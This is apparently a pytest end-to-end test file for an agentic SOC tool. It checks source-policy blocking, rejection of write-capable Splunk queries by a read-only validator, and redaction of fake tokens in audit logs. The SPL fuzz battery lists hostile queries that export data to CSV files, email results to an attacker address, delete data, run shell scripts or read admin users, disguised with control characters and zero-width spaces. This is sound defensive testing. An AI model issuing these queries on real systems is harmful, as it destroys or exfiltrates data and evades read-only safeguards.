"""Tier 5 white-box adversarial hardening E2E tests for soclens-agentic-soc."""

from __future__ import annotations

import json
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Any

import pytest

import tests.e2e.agentic_mocks as _mocks
from tests.e2e.agentic_mocks import (
    MockOSINTServer,
    assert_zero_mutating_http_requests,
)

# Re-export shared E2E fixtures for pytest discovery.
v21_workspace = _mocks.v21_workspace
agentic_workspace = _mocks.agentic_workspace
mock_rf_server = _mocks.mock_rf_server
mock_splunk_es_server = _mocks.mock_splunk_es_server
mock_s1_server = _mocks.mock_s1_server
mock_agentic_llm_server = _mocks.mock_agentic_llm_server
mock_osint_server = _mocks.mock_osint_server

pytestmark = [pytest.mark.e2e, pytest.mark.tier5]

# ==============================================================================
# 1. F4: GitHub PAT Prefixes & URL Query Delimiter Preservation End-to-End
# ==============================================================================

# ==============================================================================
# 2. F5: Prompt Injection Boundary Escape (untrusted_event_context & tool_result)
# ==============================================================================

# ==============================================================================
# 3. F3 x F6: unified_research_target Enforces recorded_future_enabled=False
# ==============================================================================

@pytest.mark.feature("F3")
@pytest.mark.feature("F6")
def test_tier5_f3_f6_unified_research_target_respects_recorded_future_disabled_policy(
    agentic_workspace: Path,
    monkeypatch: pytest.MonkeyPatch,
    mock_rf_server: Any,
    mock_osint_server: MockOSINTServer,
) -> None:
    from soclens.agent.audit import AuditLogStore
    from soclens.agent.policy import AIPolicyConfig
    from soclens.agent.tools import build_default_readonly_registry
    from soclens.connectors.recorded_future import RecordedFutureClient

    rf_client = RecordedFutureClient()
    osint_client = mock_osint_server.make_client(workspace_dir=agentic_workspace)
    registry = build_default_readonly_registry(
        rf_client=rf_client,
        osint_client=osint_client,
    )
    audit = AuditLogStore()
    policy = AIPolicyConfig(recorded_future_enabled=False, watchlists_osint_enabled=True)

    rf_before = len(mock_rf_server.requests_log)

    # 1. Explicit include_rf=True, include_osint=False -> fail closed with source_disabled:recorded_future
    blocked_res = registry.execute(
        "unified_research_target",
        {"query": "198.51.100.10", "include_rf": True, "include_osint": False},
        mode="full_investigation",
        policy=policy,
        audit=audit,
        run_id="t5-rf-disabled-1",
        event_key="rf_alert::t5-rf-1",
        provider="openai",
    )
    assert blocked_res["ok"] is False
    assert blocked_res["blocked"] is True
    assert blocked_res["rule"] == "source_disabled:recorded_future"
    assert len(mock_rf_server.requests_log) == rf_before

    blocked_audit = audit.query(run_id="t5-rf-disabled-1", event_type="blocked_action")
    assert len(blocked_audit) == 1
    assert blocked_audit[0].payload.get("rule") == "source_disabled:recorded_future"

    # 2. include_rf=True, include_osint=True -> clamps include_rf=False, runs OSINT only, 0 RF HTTP calls
    osint_before = len(mock_osint_server.requests_log)
    clamped_res = registry.execute(
        "unified_research_target",
        {"query": "198.51.100.10", "include_rf": True, "include_osint": True},
        mode="full_investigation",
        policy=policy,
        audit=audit,
        run_id="t5-rf-disabled-2",
        event_key="rf_alert::t5-rf-2",
        provider="openai",
    )
    assert clamped_res["ok"] is True
    assert clamped_res.get("policy_clamped", {}).get("include_rf") is False
    assert len(mock_rf_server.requests_log) == rf_before, "RecordedFutureServer must receive 0 calls"
    assert len(mock_osint_server.requests_log) > osint_before

    dossier = clamped_res["result"]
    assert isinstance(dossier, dict)
    # Verify no RF modules executed in dossier while OSINT data succeeded
    assert not dossier.get("rf_sections")
    assert audit.query(run_id="t5-rf-disabled-2", event_type="blocked_action")

    assert_zero_mutating_http_requests(rf_server=mock_rf_server)

# ==============================================================================
# 4. F5: Shared LocalLLMClient Survives Provider Override & Closes Ephemeral
# ==============================================================================

# ==============================================================================
# 6. F2: SPL Adversarial Lexer Fuzz Battery
# ==============================================================================

@pytest.mark.feature("F2")
def test_tier5_f2_spl_adversarial_lexer_fuzz_battery(
    agentic_workspace: Path,
    mock_splunk_es_server: Any,
) -> None:
    from soclens.agent.audit import AuditLogStore
    from soclens.agent.policy import AIPolicyConfig
    from soclens.agent.tools import (
        FORBIDDEN_SPL_COMMANDS,
        build_default_readonly_registry,
        validate_readonly_spl,
    )
    from soclens.connectors.splunk import SplunkClient

    splunk_client = SplunkClient()
    registry = build_default_readonly_registry(splunk_client=splunk_client)
    audit = AuditLogStore()
    policy = AIPolicyConfig()

    adversarial_queries: list[str] = [
        "index=main\r| outputlookup exfil.csv",
        "index=main\x0b| outputcsv leak.csv",
        "index=main\x0c| sendemail to=evil@attacker.test",
        "index=main\u00a0|\u00a0delete",
        "index=main |\u200boutputlookup evil.csv",
        "search [search index=main | eval x=1 [| outputlookup nested.csv]]",
        r'index=main msg="safe \\" | outputlookup escaped_quote.csv',
        "index=main msg='safe' \"test\" | collect index=summary",
        "index=main ```comment before pipe``` | ```inline``` outputlookup evil.csv",
        "index=main [search index=a] | outputlookup after_subsearch.csv",
        "index=main [] | stats count",
        "index=main\x00 | stats count",
        "index=main `my_macro(arg)` | stats count",
        "index=main; delete",
        "index=main | savedsearch run_remediation",
        "| rest /services/admin/users",
        "| script python evil.py",
        "| run shell_cmd",
        "| map search=\"search index=main | outputlookup m.csv\"",
        "| mcollect index=summary",
        "| meventcollect index=summary",
        "| tscollect namespace=evil",
        "| outputtext file=/tmp/evil.txt",
        "| sendalert email",
        "| dump basefilename=exfil",
    ]
    # Also ensure every single command in FORBIDDEN_SPL_COMMANDS is rejected!
    for cmd in sorted(FORBIDDEN_SPL_COMMANDS):
        adversarial_queries.append(f"index=main | {cmd} arg=1")

    es_requests_before = len(mock_splunk_es_server.requests_log)
    for idx, spl in enumerate(adversarial_queries):
        ok, reason = validate_readonly_spl(spl)
        assert ok is False, f"Adversarial SPL bypassed validator: {spl!r}"
        assert reason

        exec_res = registry.execute(
            "splunk_search",
            {"spl": spl},
            mode="full_investigation",
            policy=policy,
            audit=audit,
            run_id=f"t5-spl-{idx}",
            event_key="splunk_es::1001::t5-spl",
            provider="openai",
        )
        assert exec_res["ok"] is False
        assert exec_res["blocked"] is True
        assert exec_res["rule"] == "spl_readonly_violation"
        assert audit.query(run_id=f"t5-spl-{idx}", event_type="blocked_action")

    assert len(mock_splunk_es_server.requests_log) == es_requests_before

    benign_queries = [
        "| tstats count where index=_internal by sourcetype",
        'index=main msg="outputlookup is a string literal" | stats count',
        "| inputlookup asset_lookup.csv | head 10",
        "index=main\n| stats count by src\n| sort - count",
    ]
    for spl in benign_queries:
        ok, reason = validate_readonly_spl(spl)
        assert ok is True, f"Benign SPL falsely rejected ({reason}): {spl!r}"

    assert_zero_mutating_http_requests(es_server=mock_splunk_es_server)

# ==============================================================================
# 7. F5: Mid-Batch max_tool_steps, Period-3 Cycle Halt & Nested </tool_call>
# ==============================================================================

# ==============================================================================
# 8. F7 x F8: Concurrent Enqueue, Cancel/Unmark Retry & Corrupt Store Recovery
# ==============================================================================

# ==============================================================================
# 10. F4: Concurrent Audit Redaction & Linear CPU Budget
# ==============================================================================

@pytest.mark.feature("F4")
def test_tier5_f4_concurrent_audit_redaction_and_linear_cpu_budget(
    agentic_workspace: Path,
) -> None:
    from soclens.agent.audit import AuditEntry, AuditLogStore, redact_sensitive_data

    store = AuditLogStore()
    canaries = (
        "gho_ConcurrentSecret000011112222",
        "ghu_ConcurrentSecret000011112222",
        "ghs_ConcurrentSecret000011112222",
        "ghr_ConcurrentSecret000011112222",
        "github_pat_11CONCURRENT0000_secret999999",
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ0NSJ9.sig987654321",
        "conc_url_secret_777",
        "conc_nested_secret_888",
    )

    def _worker(worker_idx: int) -> None:
        for seq in range(15):
            pat = canaries[seq % 5]
            store.append(
                AuditEntry(
                    entry_id=f"w{worker_idx}-{seq}",
                    timestamp="",
                    run_id=f"run-{worker_idx}",
                    event_key=f"rf_alert::conc-{worker_idx}-{seq}",
                    provider=f"openai Bearer <REDACTED>{canaries[7]}",
                    mode="full_investigation",
                    event_type="prompt",
                    reason=f"Check [?auth={canaries[6]}] and {pat}",
                    payload={
                        "token_blob": f"{pat} {canaries[5]}",
                        "url": f"(https://example.com/?auth={canaries[6]})",
                    },
                )
            )

    with ThreadPoolExecutor(max_workers=6) as pool:
        list(pool.map(_worker, range(6)))

    lines = store.path.read_text(encoding="utf-8").splitlines()
    assert len(lines) == 90
    for line in lines:
        parsed = json.loads(line)
        assert isinstance(parsed, dict)

    raw_disk = store.path.read_text(encoding="utf-8")
    for canary in canaries:
        assert canary not in raw_disk, f"Concurrent append leaked {canary!r}"

    # Verify linear CPU scaling via time.process_time() on new GitHub PAT & URL delimiter patterns
    small_payload = (
        "token=gho_AbCdEf0123456789 [?auth=sec123] (https://ex.com/?auth=sec456) " * 100
    )
    t0 = time.process_time()
    out_small = redact_sensitive_data(small_payload)
    dt_small = time.process_time() - t0

    large_payload = (
        "token=gho_AbCdEf0123456789 [?auth=sec123] (https://ex.com/?auth=sec456) " * 2000
    )
    t1 = time.process_time()
    out_large = redact_sensitive_data(large_payload)
    dt_large = time.process_time() - t1

    assert "gho_AbCdEf0123456789" not in out_large
    assert "[?auth=<REDACTED>]" in out_large
    assert "(https://ex.com/?auth=<REDACTED>)" in out_large
    assert redact_sensitive_data(out_large) == out_large
    assert dt_large < 0.75, f"Linear CPU budget exceeded: {dt_large:.4f}s"
    assert dt_large < max(0.15, dt_small * 40), (
        f"Non-linear CPU scaling: small={dt_small:.4f}s vs large={dt_large:.4f}s"
    )
    assert out_small

# ==============================================================================
# 11. F5: Caller-Owned (_owns_stop_event=False) + Per-Run stop_event Dual Cancel
# ==============================================================================

